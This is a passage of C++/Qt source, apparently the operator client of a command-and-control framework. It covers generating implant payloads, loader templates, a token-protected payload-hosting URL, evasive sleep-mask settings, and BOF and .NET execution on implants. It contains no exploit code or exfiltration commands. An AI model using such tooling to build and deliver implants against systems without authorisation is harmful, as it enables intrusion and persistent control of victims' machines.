    m_api.getLoader(jsonId(loader.value(QStringLiteral("id"))));
}

void MainWindow::deleteLoader()
{
    const QJsonObject loader = loaderRecordAt(m_loadersTable);
    if (!requireSelection(statusMessageSink(), !loader.isEmpty(),
                          QStringLiteral("a loader template"))) {
        return;
    }
    const qint64 id = jsonId(loader.value(QStringLiteral("id")));
    if (confirmDestructive(this, QStringLiteral("Delete loader template"),
                            QStringLiteral("Delete loader template %1 (%2)?")
                                .arg(loader.value(QStringLiteral("name")).toString())
                                .arg(id))) {
        m_api.deleteLoader(id);
    }
}

QJsonObject MainWindow::chooseLoader()
{
    if (m_loaders.isEmpty()) {
        showStatusMessage(QStringLiteral("no loader templates — add one in the Loaders tab"),
                          kStatusNoticeMs);
        return {};
    }
    QStringList names;
    for (const QJsonValue &value : m_loaders) {
        const QJsonObject loader = value.toObject();
        names << QStringLiteral("%1 (%2)")
                     .arg(loader.value(QStringLiteral("name")).toString(),
                          loader.value(QStringLiteral("kind")).toString());
    }
    bool ok = false;
    const QString picked = QInputDialog::getItem(this, QStringLiteral("Use loader template"),
                                                 QStringLiteral("Template:"), names, 0, false, &ok);
    if (!ok) {
        return {};
    }
    const int index = names.indexOf(picked);
    return index >= 0 ? m_loaders.at(index).toObject() : QJsonObject();
}

void MainWindow::downloadPayloadWithLoader()
{
    const QJsonObject payload = selectedPayload();
    if (!requireSelection(statusMessageSink(), !payload.isEmpty(),
                          QStringLiteral("a payload"))) {
        return;
    }
    if (payload.value(QStringLiteral("artifact")).toString() != QLatin1String("bin")) {
        showStatusMessage(QStringLiteral("loader rendering requires a bin payload"),
                          kStatusNoticeMs);
        return;
    }
    const QString status = payload.value(QStringLiteral("status")).toString();
    if (status != QLatin1String("ready")) {
        showStatusMessage(QStringLiteral("payload not downloadable: %1").arg(status),
                          kStatusNoticeMs);
        return;
    }
    const QJsonObject loader = chooseLoader();
    if (loader.isEmpty()) {
        return;
    }
    // Suggest the server's rendered file name: payload base + loader kind.
    QString suggested = payload.value(QStringLiteral("name")).toString();
    const int dot = suggested.lastIndexOf(QLatin1Char('.'));
    if (dot > 0) {
        suggested = suggested.left(dot);
    }
    suggested += QLatin1Char('.') + loader.value(QStringLiteral("kind")).toString();
    const QString path = QFileDialog::getSaveFileName(
        this, QStringLiteral("Save rendered loader"), suggested);
    if (path.isEmpty()) {
        return;
    }
    m_api.downloadPayloadWithLoader(jsonId(payload.value(QStringLiteral("id"))),
                                    jsonId(loader.value(QStringLiteral("id"))), path);
}

void MainWindow::generatePayload(const QString &preselectListenerId)
{
    if (!requireConnection(statusMessageSink(), m_api.isConfigured())) {
        return;
    }
    if (m_listeners.isEmpty()) {
        showStatusMessage(
            QStringLiteral("no listeners — add one in the Listeners tab"),
            kStatusNoticeMs);
        return;
    }
    PayloadGeneratorDialog dialog(m_listeners, preselectListenerId, this);
    if (dialog.exec() != QDialog::Accepted) {
        return;
    }
    const QString listenerId = dialog.selectedListenerId();
    m_api.generatePayload(listenerId, dialog.options());
    showStatusMessage(
        QStringLiteral("building payload via listener %1...").arg(listenerId),
        kStatusNoticeMs);
}

void MainWindow::downloadPayload()
{
    const QJsonObject payload = selectedPayload();
    if (!requireSelection(statusMessageSink(), !payload.isEmpty(),
                          QStringLiteral("a payload"))) {
        return;
    }
    const QString status = payload.value(QStringLiteral("status")).toString();
    if (status != QLatin1String("ready")) {
        showStatusMessage(QStringLiteral("payload not downloadable: %1").arg(status),
                          kStatusNoticeMs);
        return;
    }
    const QString suggested = payload.value(QStringLiteral("name")).toString();
    const QString path =
        QFileDialog::getSaveFileName(this, QStringLiteral("Save payload"), suggested);
    if (path.isEmpty()) {
        return;
    }
    const qint64 id = jsonId(payload.value(QStringLiteral("id")));
    // The record's size verifies the transfer (audit §5.3); the payload
    // record carries no digest, so the size check is the bound here.
    const qint64 expectedSize = jsonId(payload.value(QStringLiteral("size")));
    m_api.downloadPayload(id, path, expectedSize);
}

void MainWindow::deletePayload()
{
    const QJsonObject payload = selectedPayload();
    if (!requireSelection(statusMessageSink(), !payload.isEmpty(),
                          QStringLiteral("a payload"))) {
        return;
    }
    const qint64 id = payload.value(QStringLiteral("id")).toVariant().toLongLong();
    if (confirmDestructive(this, QStringLiteral("Delete payload"),
                           QStringLiteral("Delete payload %1 and its build files?")
                               .arg(id))) {
        m_api.deletePayload(id);
    }
}

// ---------------------------------------------------------------- hosting
//
// Payload hosting (docs/protocol.md "Payload hosting"): a second HTTP
// surface on the server that serves built artifacts by id. The settings
// (enabled/bind/port/path/token + the live socket state) arrive via the
// settings API and the hosting_updated hub event; both feed the same
// cache, which the status label and the URL actions read.

// The host a payload fetch would actually connect to: a concrete bind
// address is reachable as-is; a wildcard bind (0.0.0.0 / ::) means "any
// interface", so the host this client connected to is the best guess.
static QString hostingReachableHost(const QJsonObject &hosting, const QString &connectedHost)
{
    const QString bind = hosting.value(QStringLiteral("bind")).toString().trimmed();
    if (bind.isEmpty() || bind == QLatin1String("0.0.0.0") || bind == QLatin1String("::")) {
        return connectedHost.isEmpty() ? QStringLiteral("server") : connectedHost;
    }
    return bind;
}

void MainWindow::configureHosting()
{
    if (!requireConnection(statusMessageSink(), m_api.isConfigured())) {
        return;
    }
    // The settings must be LOADED before the editor opens (audit §6.13):
    // setHosting() substitutes defaults for every absent field, so
    // opening the dialog while the initial fetch is still in flight (or
    // after it failed) would let the defaults overwrite the real
    // settings on OK — disabling the socket and clearing the token.
    if (m_hosting.isEmpty()) {
        m_api.fetchHosting();
        showStatusMessage(QStringLiteral("hosting settings not loaded — "
                                         "refetching, try again"),
                          kStatusNoticeMs);
        return;
    }
    HostingDialog dialog(this, m_bindAddresses);
    dialog.setHosting(m_hosting, m_baseUrl.host());
    if (dialog.exec() == QDialog::Accepted) {
        m_api.updateHosting(dialog.fields());
    }
}

// The hosting download URL for a payload: built with QUrlQuery (the token
// is percent-encoded — a token carrying "&", "#", "=", "+", "%" or a
// space used to corrupt the query or 401) and a bracketed IPv6 host.
static QString hostingUrlFor(const QJsonObject &hosting,
                             const QString &connectedHost, qint64 payloadId)
{
    QUrl url;
    url.setScheme(QStringLiteral("http"));
    url.setHost(hostingReachableHost(hosting, connectedHost));
    url.setPort(hosting.value(QStringLiteral("port")).toInt());
    url.setPath(hosting.value(QStringLiteral("path")).toString());
    QUrlQuery query;
    query.addQueryItem(QStringLiteral("payload_id"),
                       payloadId > 0 ? QString::number(payloadId)
                                     : QStringLiteral("<id>"));
    const QString token = hosting.value(QStringLiteral("token")).toString();
    if (!token.isEmpty()) {
        query.addQueryItem(QStringLiteral("token"), token);
    }
    url.setQuery(query);
    return url.toString();
}

void MainWindow::copyHostingUrl()
{
    const QJsonObject payload = selectedPayload();
    if (!requireSelection(statusMessageSink(), !payload.isEmpty(),
                          QStringLiteral("a payload"))) {
        return;
    }
    if (m_hosting.isEmpty()) {
        // Settings not loaded yet (fetch in flight or failed): pull them
        // so the retry works once the status label fills in.
        m_api.fetchHosting();
        showStatusMessage(QStringLiteral("hosting settings not loaded — refetching"),
                          kStatusNoticeMs);
        return;
    }
    // The URL is only worth copying for a READY payload and while the
    // socket is actually serving (audit §6.7): the old code copied
    // building/failed payloads' URLs and stayed silent while hosting was
    // off or down.
    const QString status = payload.value(QStringLiteral("status")).toString();
    if (status != QLatin1String("ready")) {
        showStatusMessage(QStringLiteral("payload not downloadable: %1").arg(status),
                          kStatusNoticeMs);
        return;
    }
    const QString url =
        hostingUrlFor(m_hosting, m_baseUrl.host(),
                      jsonId(payload.value(QStringLiteral("id"))));
    QApplication::clipboard()->setText(url);
    // The console line redacts the token (audit §1.6: the full secret
    // should not ride log lines); the clipboard gets the real URL.
    QString display = url;
    const int tokenAt = display.indexOf(QStringLiteral("token="));
    if (tokenAt >= 0) {
        int end = display.indexOf(QLatin1Char('&'), tokenAt);
        if (end < 0) {
            end = display.size();
        }
        display.replace(tokenAt, end - tokenAt, QStringLiteral("token=<redacted>"));
    }
    notifyHostingUrlCopied(display);
    if (!m_hosting.value(QStringLiteral("listening")).toBool()) {
        showStatusMessage(QStringLiteral("hosting is not listening — the URL "
                                         "works once it is up"),
                          kStatusNoticeMs);
    }
}

void MainWindow::onHostingUpdated(const QJsonObject &hosting)
{
    applyHostingUpdate(hosting, true);
}

void MainWindow::applyHostingUpdate(const QJsonObject &hosting, bool announce)
{
    if (hosting.isEmpty()) {
        return;
    }
    m_hosting = hosting;
    updateHostingStatusLabel();
    if (!announce) {
        return;
    }
    // Log lines name the endpoint the socket is/was bound to (the fetch
    // URL lives in the status label tooltip / Copy hosting URL); an
    // empty bind falls back to the connected host.
    const QString bind = hosting.value(QStringLiteral("bind")).toString().trimmed();
    const QString endpoint = bind.isEmpty() ? hostingReachableHost(hosting, m_baseUrl.host()) : bind;
    const int port = hosting.value(QStringLiteral("port")).toInt();

    const QString bindError = hosting.value(QStringLiteral("bind_error")).toString();
    if (!bindError.isEmpty()) {
        notifyHostingBindError(endpoint, port, bindError);
        return;
    }
    if (hosting.value(QStringLiteral("enabled")).toBool()) {
        appendConsole(QStringLiteral("payload hosting on — %1:%2%3")
                          .arg(endpoint)
                          .arg(port)
                          .arg(hosting.value(QStringLiteral("path")).toString()));
    } else {
        appendConsole(QStringLiteral("payload hosting off — was bound to %1:%2")
                          .arg(endpoint)
                          .arg(port));
    }
}

void MainWindow::updateHostingStatusLabel()
{
    // Status-bar twin: "| PldSrv: On" next to the connection label.
    // Shown only while hosting is actually serving — a bind failure is
    // reported through the Payloads-tab label below. The full endpoint
    // remains available in the tooltip.
    if (m_hostingServerLabel) {
        // The enabled setting only describes the desired state. The
        // server's listening flag is the live socket state: bound and
        // accepting requests.
        const bool serving = !m_hosting.isEmpty()
            && m_hosting.value(QStringLiteral("listening")).toBool();
        if (serving) {
            const int port = m_hosting.value(QStringLiteral("port")).toInt();
            const QString path = m_hosting.value(QStringLiteral("path")).toString();
            m_hostingServerLabel->setText(QStringLiteral("| PldSrv: On"));
            m_hostingServerLabel->setToolTip(
                QStringLiteral("Payload hosting: http://%1:%2%3?payload_id=<id>")
                    .arg(hostingReachableHost(m_hosting, m_baseUrl.host()))
                    .arg(port)
                    .arg(path));
            m_hostingServerLabel->show();
        } else {
            m_hostingServerLabel->hide();
            m_hostingServerLabel->setToolTip(QString());
        }
        updateStatusMessageLayout();
    }
    if (!m_hostingStatusLabel) {
        return;
    }
    if (m_hosting.isEmpty()) {
        m_hostingStatusLabel->setText(QString());
        m_hostingStatusLabel->setToolTip(QString());
        return;
    }
    const QString bindError = m_hosting.value(QStringLiteral("bind_error")).toString();
    if (!bindError.isEmpty()) {
        m_hostingStatusLabel->setText(QStringLiteral("hosting: bind error"));
        m_hostingStatusLabel->setToolTip(bindError);
        return;
    }
    // The label reflects the LIVE socket state, not just the enabled
    // setting (audit §6.7): "hosting: on" based only on `enabled` lied
    // whenever the socket was down or had failed to bind.
    if (m_hosting.value(QStringLiteral("listening")).toBool()) {
        const int port = m_hosting.value(QStringLiteral("port")).toInt();
        const QString path = m_hosting.value(QStringLiteral("path")).toString();
        // The label shows the configured bind address so a change is
        // visible at a glance; the tooltip carries the URL a fetch
        // would actually use (wildcard binds fall back to the
        // connected host — see hostingReachableHost).
        const QString bind = m_hosting.value(QStringLiteral("bind")).toString().trimmed();
        const QString labelHost = bind.isEmpty()
            ? (m_baseUrl.host().isEmpty() ? QStringLiteral("server")
                                          : m_baseUrl.host())
            : bind;
        m_hostingStatusLabel->setText(
            QStringLiteral("hosting: on — %1:%2%3").arg(labelHost).arg(port).arg(path));
        m_hostingStatusLabel->setToolTip(
            hostingUrlFor(m_hosting, m_baseUrl.host(), 0));
    } else if (m_hosting.value(QStringLiteral("enabled")).toBool()) {
        m_hostingStatusLabel->setText(
            QStringLiteral("hosting: on (socket down)"));
        m_hostingStatusLabel->setToolTip(
            QStringLiteral("enabled, but the socket is not serving "
                           "(bind error or rebinding)"));
    } else {
        m_hostingStatusLabel->setText(QStringLiteral("hosting: off"));
        m_hostingStatusLabel->setToolTip(
            QStringLiteral("payload hosting is off (Payload hosting...)"));
    }
}

QJsonObject MainWindow::selectedPayload() const
{
    if (!m_payloadsTable || m_payloadsTable->currentRow() < 0) {
        return {};
    }
    QTableWidgetItem *item = m_payloadsTable->item(m_payloadsTable->currentRow(), 0);
    if (!item) {
        return {};
    }
    return item->data(Qt::UserRole + 1).toJsonObject();
}

void MainWindow::onPayloadRowChanged(int row, int)
{
    if (row < 0) {
        return;
    }
    // Column-only moves within the same row are not new selections (the
    // old code repeated the console message on every cell click —
    // audit §7.4).
    if (m_lastRows.value(m_payloadsTable, -1) == row) {
        return;
    }
    m_lastRows.insert(m_payloadsTable, row);
    const QJsonObject payload = selectedPayload();
    if (payload.isEmpty()) {
        return;
    }
    const QString status = payload.value(QStringLiteral("status")).toString();
    if (status == QLatin1String("failed")) {
        const QString log = payload.value(QStringLiteral("log")).toString();
        if (!log.isEmpty()) {
            appendConsole(QStringLiteral("build log for payload %1 (tail):\n%2")
                              .arg(QString::number(jsonId(payload.value(QStringLiteral("id")))))
                              .arg(log));
        }
    }
}

// Right-click menu on the payloads table. Cobalt Strike style: the menu
// applies to the row under the cursor — select it first, then offer the
// full-details dialog plus Download/Delete (the toolbar buttons' actions).
void MainWindow::showPayloadsMenu(const QPoint &pos)
{
    QTableWidgetItem *item = m_payloadsTable->itemAt(pos);
    if (!item) {
        return;
    }
    m_payloadsTable->setCurrentCell(item->row(), 0);

    QMenu menu(this);
    auto *detailsAction = menu.addAction(QStringLiteral("Show full details"));
    detailsAction->setToolTip(QStringLiteral(
        "The complete build record: sleep technique/mask, transport, "
        "kill date, debug flag, build log..."));
    connect(detailsAction, &QAction::triggered, this,
            [this]() { showPayloadDetails(selectedPayload()); });
    menu.addSeparator();
    auto *downloadAction = menu.addAction(QStringLiteral("Download"));
    connect(downloadAction, &QAction::triggered, this,
            &MainWindow::downloadPayload);
    // Loader rendering: the same payload through a Loaders-tab template
    // (bin payloads only — the server rejects other artifacts).
    auto *downloadLoaderAction = menu.addAction(QStringLiteral("Download with loader..."));
    downloadLoaderAction->setToolTip(QStringLiteral(
        "Render this payload's bin blob through a loader template and save "
        "the result (bin payloads only)"));
    connect(downloadLoaderAction, &QAction::triggered, this,
            &MainWindow::downloadPayloadWithLoader);
    auto *hostingUrlAction = menu.addAction(QStringLiteral("Copy hosting URL"));
    hostingUrlAction->setToolTip(QStringLiteral(
        "The payload-hosting URL for this payload (the server's second "
        "HTTP surface — see the Payload hosting... button). Append "
        "&loader_id=<id> to render a template instead."));
    connect(hostingUrlAction, &QAction::triggered, this,
            &MainWindow::copyHostingUrl);
    auto *deleteAction = menu.addAction(QStringLiteral("Delete"));
    connect(deleteAction, &QAction::triggered, this,
            &MainWindow::deletePayload);
    menu.exec(m_payloadsTable->viewport()->mapToGlobal(pos));
}

// The "Show full details" dialog: the payload's complete record. The
// table shows only the ten most useful columns, so everything else the
// build carries — sleep technique/mask, transport snapshot, debug flag,
// kill date, the failed build's compiler log — surfaces here.
void MainWindow::showPayloadDetails(const QJsonObject &payload)
{
    if (!requireSelection(statusMessageSink(), !payload.isEmpty(),
                          QStringLiteral("a payload"))) {
        return;
    }
    const qint64 id = payload.value(QStringLiteral("id")).toVariant().toLongLong();

    QDialog dialog(this);
    frameDialog(&dialog, QStringLiteral("Payload %1 — full details").arg(id));

    // Descriptions mirroring the Generate dialog's combo labels, so the
    // details read the same way the build options were picked.
    static const QHash<QString, QString> kSleepTechLabels = {
        {QStringLiteral("win32"), QStringLiteral("win32 — Sleep()")},
        {QStringLiteral("nt"), QStringLiteral("nt — NtDelayExecution (ntdll)")},
        {QStringLiteral("sys"), QStringLiteral("sys — RtlGenSystemSleep (advapi32)")},
        {QStringLiteral("ekko"), QStringLiteral("ekko — ROP on a timer queue (x64)")},
        {QStringLiteral("zilean"), QStringLiteral("zilean — ROP on registered waits (x64)")},
        {QStringLiteral("foliage"), QStringLiteral("foliage — ROP on queued APCs (x64)")},
    };
    static const QHash<QString, QString> kSleepMaskLabels = {
        {QStringLiteral("none"), QStringLiteral("none — image stays readable")},
        {QStringLiteral("xor"), QStringLiteral("xor — single-byte XOR")},
        {QStringLiteral("rc4"), QStringLiteral("rc4 — SystemFunction032, fresh key per sleep")},
        {QStringLiteral("aes"), QStringLiteral("aes — AES-256-CTR, fresh key per sleep")},
        {QStringLiteral("chacha20"), QStringLiteral("chacha20 — RFC 8439 stream, fresh key per sleep")},
        {QStringLiteral("salsa20"), QStringLiteral("salsa20 — 256-bit key stream, fresh key per sleep")},
    };
    // Human-readable size (the Downloads tab's formatting); the exact
    // byte count follows in parentheses.
    const auto humanSize = [](qint64 bytes) {
        if (bytes < 1024) {
            return QStringLiteral("%1 B").arg(bytes);
        }
        double value = double(bytes);
        static const char *const units[] = {"KiB", "MiB", "GiB", "TiB"};
        int unit = -1;
        while (value >= 1024.0 && unit < 3) {
            value /= 1024.0;
            ++unit;
        }
        return QStringLiteral("%1 %2")
            .arg(value, 0, 'f', 1)
            .arg(QLatin1String(units[unit]));
    };

    // Listener name from the cached listener rows (the server nulls
    // listener_id when the listener is deleted, so a null here just
    // means "unattributed"; a missing cache entry shows the raw id).
    QString listenerText;
    const QJsonValue listenerIdValue = payload.value(QStringLiteral("listener_id"));
    if (listenerIdValue.isNull() || listenerIdValue.isUndefined()) {
        listenerText = QStringLiteral("- (unattributed)");
    } else {
        const QString listenerId = listenerIdValue.toString();
        bool found = false;
        for (const QJsonValue &value : m_listeners) {
            const QJsonObject listener = value.toObject();
            if (listener.value(QStringLiteral("id")).toString() == listenerId) {
                listenerText = QStringLiteral("%1 (%2)")
                                   .arg(listener.value(QStringLiteral("name")).toString())
                                   .arg(listenerId);
                found = true;
                break;
            }
        }
        if (!found) {
            listenerText = QStringLiteral("%1 (no longer in cache)").arg(listenerId);
        }
    }

    const QString agentId = payload.value(QStringLiteral("agent_id")).toString();
    const QString name = payload.value(QStringLiteral("name")).toString();
    const QString transport = payload.value(QStringLiteral("transport")).toString();
    const QString dnsDomain = payload.value(QStringLiteral("dns_domain")).toString();
    const QString sleepTech = payload.value(QStringLiteral("sleep_tech")).toString();
    const QString sleepMask = payload.value(QStringLiteral("sleep_mask")).toString();
    const QString killDate = payload.value(QStringLiteral("kill_date")).toString();
    const qint64 size = payload.value(QStringLiteral("size")).toVariant().toLongLong();

    auto *form = new QFormLayout;
    // One selectable, word-wrapped label per field so any value can be
    // copied out of the dialog. PLAIN TEXT format (audit §6.10): the
    // record's values are server/implant-provided and are not
    // HTML-safe — QLabel's rich-text auto-detection would render a
    // "<b>" in a name as formatting (and load markup-referenced
    // resources).
    const auto addField = [form](const QString &field, const QString &value) {
        auto *label = new QLabel(value);
        label->setTextFormat(Qt::PlainText);
        label->setTextInteractionFlags(Qt::TextSelectableByMouse);
        label->setWordWrap(true);
        form->addRow(field, label);
    };
    const auto addSection = [form](const QString &title) {
        auto *label = new QLabel(title);
        QFont font = label->font();
        font.setBold(true);
        label->setFont(font);
        form->addRow(label); // single-widget row: spans the form
    };

    addSection(QStringLiteral("Record"));
    addField(QStringLiteral("ID"), QString::number(id));
    addField(QStringLiteral("Status"), payload.value(QStringLiteral("status")).toString());
    addField(QStringLiteral("Listener"), listenerText);
    addField(QStringLiteral("Agent"),
             agentId.isEmpty() ? QStringLiteral("- (no check-in yet)") : agentId);
    addField(QStringLiteral("File name"),
             name.isEmpty() ? QStringLiteral("- (server default)") : name);
    addField(QStringLiteral("Artifact"), payload.value(QStringLiteral("artifact")).toString());
    addField(QStringLiteral("Architecture"), payload.value(QStringLiteral("arch")).toString());
    addField(QStringLiteral("Size"),
             QStringLiteral("%1 (%2 bytes)").arg(humanSize(size)).arg(size));
    addField(QStringLiteral("Created"), payload.value(QStringLiteral("created_at")).toString());

    addSection(QStringLiteral("Build config"));
    if (transport == QLatin1String("smb") ||
        !payload.value(QStringLiteral("pipe_path")).toString().isEmpty()) {
        const QString pipe = payload.value(QStringLiteral("pipe_path")).toString();
        addField(QStringLiteral("Pipe path"),
                 pipe.isEmpty() ? payload.value(QStringLiteral("host")).toString()
                                : pipe);
    } else {
        addField(QStringLiteral("Callback"),
                 QStringLiteral("%1:%2")
                     .arg(payload.value(QStringLiteral("host")).toString())
                     .arg(QString::number(payload.value(QStringLiteral("port")).toDouble(),
                                          'f', 0)));
    }
    addField(QStringLiteral("Transport"),
             dnsDomain.isEmpty() ? transport
                                 : QStringLiteral("%1 (zone: %2)").arg(transport, dnsDomain));
    addField(QStringLiteral("Sleep"),
             QStringLiteral("%1 s").arg(payload.value(QStringLiteral("sleep")).toInt()));
    addField(QStringLiteral("Jitter"),
             QStringLiteral("%1 %").arg(payload.value(QStringLiteral("jitter")).toInt()));
    addField(QStringLiteral("Sleep technique"),
             kSleepTechLabels.value(sleepTech, sleepTech));
    addField(QStringLiteral("Sleep mask"), kSleepMaskLabels.value(sleepMask, sleepMask));
    addField(QStringLiteral("Debug build"),
             payload.value(QStringLiteral("debug")).toBool()
                 ? QStringLiteral("yes — verbose stderr logging baked in")
                 : QStringLiteral("no"));
    addField(QStringLiteral("Kill date"),
             killDate.isEmpty() ? QStringLiteral("-") : killDate);

    // The compiler output tail (populated for failed builds; the row
    // selection already dumps it to the console).
    const QString log = payload.value(QStringLiteral("log")).toString();
    if (!log.isEmpty()) {
        addSection(QStringLiteral("Build log"));
        auto *logEdit = new QPlainTextEdit(log);
        logEdit->setReadOnly(true);
        logEdit->setMinimumHeight(140);
        logEdit->setMaximumHeight(220);
        form->addRow(logEdit); // full-width row under the "Build log" header
    }

    auto *buttons = new QDialogButtonBox(QDialogButtonBox::Close);
    buttons->button(QDialogButtonBox::Close)->setDefault(true);
    // The Close button carries the reject role; either way the dialog
    // just goes away.
    connect(buttons, &QDialogButtonBox::rejected, &dialog, &QDialog::accept);

    auto *root = new QVBoxLayout(&dialog);
    root->addLayout(form);
    root->addWidget(buttons);

    dialog.exec();
}

// The Docs menu's dialog: a modal DocsDialog parked on *topic* (the
// menu's two actions address the overview and the command table).
void MainWindow::showDocs(int topic)
{
    DocsDialog dialog(this, topic);
    dialog.exec();
}

// ------------------------------------------------------- artifact libraries
//
// The BOFs and Dotnet tabs (docs/protocol.md "BOFs"/"Dotnet") are the
// same flow over different stored resources: a records table, an upload
// button, right-click row actions, and a selection debug line. Plan §3.4
// keeps ONE implementation of that flow
// (the *Artifact methods below), parameterised by the ArtifactLibrary
// descriptor; bofLibrary()/dotnetLibrary() are the per-resource
// parameter table — everything the two flows do differently (file
// filter, wording, API calls, run-command syntax) is declared there.

MainWindow::ArtifactLibrary MainWindow::bofLibrary()
{
    ArtifactLibrary lib;
    lib.table = m_bofsTable;
    lib.displayName = QStringLiteral("BOF");
    lib.selectedWhat = QStringLiteral("a BOF");
    lib.emptyFileMessage = QStringLiteral("object is empty");
    lib.dialogTitle = QStringLiteral("Upload BOF object");
    lib.fileFilter = QStringLiteral("COFF object files (*.obj *.o);;All files (*)");
    lib.commandWord = QStringLiteral("bof");
    lib.runHint = QStringLiteral("'bof %1' on the selected implant");
    lib.recordNoun = QStringLiteral("object");
    // The server's BOF cap (docs/protocol.md: 1 MiB decoded), enforced
    // client-side BEFORE the read+base64 copy (audit §5.2).
    lib.maxBytes = 1024 * 1024;
    lib.upload = [this](const QString &name, const QByteArray &raw) {
        // The server enforces name uniqueness and the 1 MiB cap for BOFs
        // (docs/protocol.md "BOFs"); rejections surface as apiError lines.
        m_api.uploadBof(name, raw);
    };
    lib.remove = [this](qint64 bofId) { m_api.deleteBof(bofId); };
    lib.runCommand = [this](const QJsonObject &bof) {
        // `bof <id>` — a COFF object carries no execution mode.
        return QStringLiteral("bof %1")
            .arg(QString::number(jsonId(bof.value(QStringLiteral("id")))));
    };
    return lib;
}

MainWindow::ArtifactLibrary MainWindow::dotnetLibrary(const QString &mode)
{
    ArtifactLibrary lib;
    lib.table = m_dotnetsTable;
    lib.displayName = QStringLiteral(".NET");
    lib.selectedWhat = QStringLiteral("a .NET file");
    lib.emptyFileMessage = QStringLiteral("file is empty");
    lib.dialogTitle = QStringLiteral("Upload .NET executable");
    lib.fileFilter = QStringLiteral("Executable files (*.exe *.dll);;All files (*)");
    lib.commandWord = QStringLiteral("dotnet");
    lib.runHint = QStringLiteral("'dotnet inline %1' (or subproc) on the selected implant");
    lib.recordNoun = QStringLiteral("file");
    // No server-side cap (docs/protocol.md "Dotnet"); the bound only
    // keeps a gigantic pick from exhausting the client before upload
    // (audit §5.2).
    lib.maxBytes = 512LL * 1024 * 1024;
    lib.upload = [this](const QString &name, const QByteArray &raw) {
        // Name uniqueness is enforced server-side per (name, .NET version);
        // .NET uploads have NO size cap (docs/protocol.md "Dotnet").
        // Rejections surface as apiError lines.
        m_api.uploadDotnet(name, raw);
    };
    lib.remove = [this](qint64 dotnetId) { m_api.deleteDotnet(dotnetId); };
    lib.runCommand = [this, mode](const QJsonObject &dotnet) {
        // `dotnet <mode> <id>` — the execution mode is ALWAYS explicit
        // (inline|subproc); the run dialog picks it (docs/protocol.md
        // "Dotnet"). The id is unambiguous even when several versions of
        // one tool name are stored.
        return QStringLiteral("dotnet %1 %2")
            .arg(mode, QString::number(jsonId(dotnet.value(QStringLiteral("id")))));
    };
    return lib;
}

// BOFs use the five original columns. Dotnet adds a sixth, .net version
// column; the population logic is otherwise identical.
void MainWindow::populateArtifactTable(QTableWidget *table, const QJsonArray &records,
                                       bool includeDotnetVersion)
{
    table->setRowCount(static_cast<int>(records.size()));
    int row = 0;
    for (const QJsonValue &value : records) {
        const QJsonObject record = value.toObject();
        const qint64 id = jsonId(record.value(QStringLiteral("id")));

        auto *idItem = new QTableWidgetItem(QString::number(id));
        idItem->setData(Qt::UserRole, QString::number(id));
        // The full record rides along so Run/Delete need no extra fetch.
        idItem->setData(Qt::UserRole + 1, QVariant::fromValue(record));
        table->setItem(row, 0, idItem);
        table->setItem(row, 1,
                         new QTableWidgetItem(record.value(QStringLiteral("name")).toString()));
        const QString sha = record.value(QStringLiteral("sha256")).toString();
        // Both artifact libraries show the full digest; the row's cached
        // record and selection debug line keep it available too.
        table->setItem(row, 2, new QTableWidgetItem(sha));
        table->setItem(
            row, 3,
            new QTableWidgetItem(QString::number(jsonId(record.value(QStringLiteral("size"))))));
        table->setItem(row, 4,
                         new QTableWidgetItem(record.value(QStringLiteral("created_at")).toString()));
        if (includeDotnetVersion) {
            const QString version =
                record.value(QStringLiteral("dotnet_version")).toString();
            table->setItem(row, 5, new QTableWidgetItem(
                                       version.isEmpty() ? QStringLiteral("N/A") : version));
        }
        row++;
    }
    // The rows are new: the row-change tracker must not skip the
    // re-selection's debug line (audit §7.4).
    m_lastRows.insert(table, -1);
}

// The selected record's full row — it rides along on column 0's
// UserRole+1 (populateArtifactTable), so Run/Delete need no extra
// fetch. Both libraries select the same way.
QJsonObject MainWindow::selectedArtifactRecord(QTableWidget *table)
{
    if (!table || table->currentRow() < 0) {
        return {};
    }
    QTableWidgetItem *item = table->item(table->currentRow(), 0);
    if (!item) {
        return {};
    }
    return item->data(Qt::UserRole + 1).toJsonObject();
}

// Upload flow: connection guard → file pick → size cap → checked read →
// empty check → API call → "uploading..." notice. The per-resource parts
// (dialog title and filter, empty-file wording, the cap, the API call
// itself) all live in the descriptor. Read failures and cap breaches get
// the persistent record too (audit §6.9: a transient status alone is
// easy to miss), and the local digest is recorded for the upload
// confirmation's sha256 comparison (audit §5.3).
void MainWindow::uploadArtifact(const ArtifactLibrary &lib)
{
    if (!requireConnection(statusMessageSink(), m_api.isConfigured())) {
        return;
    }
    const QString path =
        QFileDialog::getOpenFileName(this, lib.dialogTitle, QString(), lib.fileFilter);
    if (path.isEmpty()) {
        return;
    }
    const QFileInfo info{path};
    if (!info.exists() || !info.isFile()) {
        appendConsole(QStringLiteral("not a file: %1").arg(path));
        recordClientEvent(QStringLiteral("upload"),
                          QStringLiteral("not a file: %1").arg(path),
                          /*bad=*/true);
        showStatusMessage(QStringLiteral("not a file: %1").arg(path),
                          kStatusErrorMs);
        return;
    }
    // Enforce the cap BEFORE the read+base64 copy (audit §5.2): the old
    // flow read and encoded the whole file, then let the server reject
    // it — a multi-gigabyte pick could exhaust the client first.
    if (lib.maxBytes > 0 && info.size() > lib.maxBytes) {
        const QString message =
            QStringLiteral("%1 too large: %2 bytes (cap %3)")
                .arg(lib.displayName)
                .arg(info.size())
                .arg(lib.maxBytes);
        appendConsole(message);
        recordClientEvent(QStringLiteral("upload"), message, /*bad=*/true);
        showStatusMessage(message, kStatusErrorMs);
        return;
    }
    QFile file{path};
    if (!file.open(QIODevice::ReadOnly)) {
        const QString message = QStringLiteral("could not read %1: %2")
                                    .arg(path, file.errorString());
        appendConsole(message);
        recordClientEvent(QStringLiteral("upload"), message, /*bad=*/true);
        showStatusMessage(message, kStatusErrorMs);
        return;
    }
    const QByteArray raw = file.readAll();
    const QFile::FileError readError = file.error();
    file.close();
    if (readError != QFile::NoError) {
        // A failed/partial read used to ride a success upload (audit
        // §5.2): the old code never checked QFile::error().
        const QString message = QStringLiteral("could not read %1: %2")
                                    .arg(path, file.errorString());
        appendConsole(message);
        recordClientEvent(QStringLiteral("upload"), message, /*bad=*/true);
        showStatusMessage(message, kStatusErrorMs);
        return;
    }
    if (raw.isEmpty()) {
        appendConsole(lib.emptyFileMessage);
        recordClientEvent(QStringLiteral("upload"), lib.emptyFileMessage,
                          /*bad=*/true);
        showStatusMessage(lib.emptyFileMessage, kStatusErrorMs);
        return;
    }
    // Name after the file. Rejections — duplicate name/version pairs, and
    // for BOFs the 1 MiB cap (.NET has none; docs/protocol.md) — surface
    // as apiError lines from the API client. The local digest is recorded
    // for the confirmation's sha256 comparison (audit §5.3).
    const QString name = QFileInfo{path}.fileName();
